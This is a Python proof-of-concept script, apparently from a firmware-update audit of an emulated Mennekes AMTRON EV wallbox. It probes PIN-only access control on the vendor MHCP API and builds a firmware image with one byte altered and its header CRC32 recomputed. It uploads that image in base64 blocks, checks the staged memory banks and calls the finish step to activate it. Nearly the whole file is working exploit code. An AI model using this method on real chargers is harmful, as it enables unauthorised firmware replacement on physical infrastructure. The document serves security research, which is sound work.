"""Stage 2 (main PoC): drive the vendor MHCP firmware-update API of the emulated wallbox with a
TAMPERED firmware image (one byte changed, header CRC32 recomputed by the attacker).

usage (via emu_run.py):   emu_run.py <run> poc_full   env: PIN=12345678 FIXCRC=1 FINISH=1
"""
import os, sys, time, json, base64, hashlib, zlib, struct
from pathlib import Path
from common import Client, api
FW = '/home/tangzhizhuo/FirmwareUpdateAudit/downloads/batch_06/mennekes/AMTRON_HCC3_1_13_10141.bin'
def build(fixcrc):
    orig = Path(FW).read_bytes()
    img = bytearray(orig)
    off = img.find(b'<title>MENNEKES AMTRON</title>')
    assert off > 0, 'title not found'
    img[off + 8] = ord('X')                      # <title>MENXEKES AMTRON</title>  (one byte)
    E, S = struct.unpack_from('<II', img, 16)[0], struct.unpack_from('<II', img, 12)[0]
    if fixcrc:
        struct.pack_into('<I', img, 0, zlib.crc32(bytes(img[4:4 + E - S])) & 0xffffffff)
    return orig, bytes(img), off
def run(ctx):
    pin = os.environ.get('PIN', '12345678'); fixcrc = os.environ.get('FIXCRC', '1') == '1'
    do_finish = os.environ.get('FINISH', '1') == '1'; chunk = int(os.environ.get('CHUNK', '512'))
    c = Client(ctx, 'poc'); r = {'pin': pin, 'fixcrc': fixcrc}
    def st(res): return [res[0], res[2].decode('latin1', 'replace')[:300], round(res[4], 3)]
    # 1. access control is only the PIN query parameter
    r['QSInfo_wrong_pin'] = st(api(c, 'GET', '/MHCP/1.1/QSInfo', '1234', tag='a1'))
    r['QSInfo_no_pin'] = st(c.raw('GET', '/MHCP/1.1/QSInfo?Date=1', ['Host: 192.168.0.100:25000', 'Accept: application/json'], tag='a2'))
    for p in ('1111', '999999', '12345678'):
        r['QSInfo_pin_' + p] = st(api(c, 'GET', '/MHCP/1.1/QSInfo', p, tag='a3_' + p))
    # 2. update state machine before initialisation
    r['Validate_before_Init'] = st(api(c, 'GET', '/MHCP/1.0/ValidateSWUpdate', pin, tag='b1'))
    # 3. init (erases the staging bank) and wait for it
    r['Init'] = st(api(c, 'GET', '/MHCP/1.0/InitSWUpdate', pin, tag='b2'))
    # (no ValidateSWUpdate here: the vendor UI calls it only after the last block)
    time.sleep(1.0)
    if 'OK' not in r['Init'][1]: return r
    # 4. upload the tampered image in <chunk>-byte base64 blocks, exactly as the vendor web UI does
    orig, img, off = build(fixcrc)
    Path(ctx['out'], 'poc', 'tampered.bin').write_bytes(img)
    r['tamper_offset_hex'] = '%#x' % off
    r['sha256_original'] = hashlib.sha256(orig).hexdigest(); r['sha256_tampered'] = hashlib.sha256(img).hexdigest()
    r['crc32_word0_original'] = '%08x' % struct.unpack_from('<I', orig)[0]; r['crc32_word0_tampered'] = '%08x' % struct.unpack_from('<I', img)[0]
    r['crc32_payload_tampered'] = '%08x' % (zlib.crc32(img[4:4 + struct.unpack_from('<II', img, 12)[1] - struct.unpack_from('<I', img, 12)[0]]) & 0xffffffff)
    n = (len(img) + chunk - 1) // chunk; r['blocks_total'] = n; r['chunk'] = chunk
    bad = []; t0 = time.time(); first = []; last = []
    for i in range(n):
        blk = img[i * chunk:(i + 1) * chunk]
        res = api(c, 'POST', '/MHCP/1.0/SendSWBlock', pin, {'Block': base64.b64encode(blk).decode()},   # vendor JS body is {Block:btoa(chunk)}; Pin travels in the URL
                  tag=('c_%04d' % i) if i < 2 or i >= n - 2 else None, quiet=not (i < 2 or i >= n - 2), keep=True)
        s = res[0]
        if i < 3: first.append([i, s, res[2].decode('latin1', 'replace')[:80], round(res[4], 3), res[5]])
        if i >= n - 2: last.append([i, s, res[2].decode('latin1', 'replace')[:80], round(res[4], 3), res[5]])
        if ' 200 ' not in s: bad.append([i, s, res[2].decode('latin1', 'replace')[:120]])
        if len(bad) > 5: break
        if i % 512 == 0: ctx['log']('block %d/%d %.1fs' % (i, n, time.time() - t0))
    r['upload_seconds'] = round(time.time() - t0, 1); r['blocks_sent'] = i + 1; r['bad_blocks'] = bad[:6]
    r['first_blocks'] = first; r['last_blocks'] = last
    if bad: return r
    # 5. device-side validation: CRC32 over the staged bytes against the CRC word of the uploaded file
    time.sleep(0.5)
    r['ValidateSWUpdate'] = st(api(c, 'GET', '/MHCP/1.0/ValidateSWUpdate', pin, tag='d1'))
    ctx['hmp']('pmemsave 0x60000000 0x181200 %s/poc/staged_bank0.bin' % ctx['out'])
    ctx['hmp']('pmemsave 0x60200000 0x181200 %s/poc/staged_bank1.bin' % ctx['out'])
    for bank in (0, 1):
        p = Path(ctx['out'], 'poc', 'staged_bank%d.bin' % bank)
        if p.exists():
            d = p.read_bytes()
            r['staged_bank%d_equal_tampered' % bank] = (d == img)
            if d != img:
                r['staged_bank%d_equal_tampered_prefix' % bank] = next((k for k in range(len(img)) if d[k] != img[k]), None)
    # 6. finish: the device re-checks the CRC, sets the activation flag and restarts
    if do_finish:
        r['FinishSWUpdate'] = st(api(c, 'GET', '/MHCP/1.0/FinishSWUpdate', pin, tag='e1'))
    time.sleep(2.0)
    return r
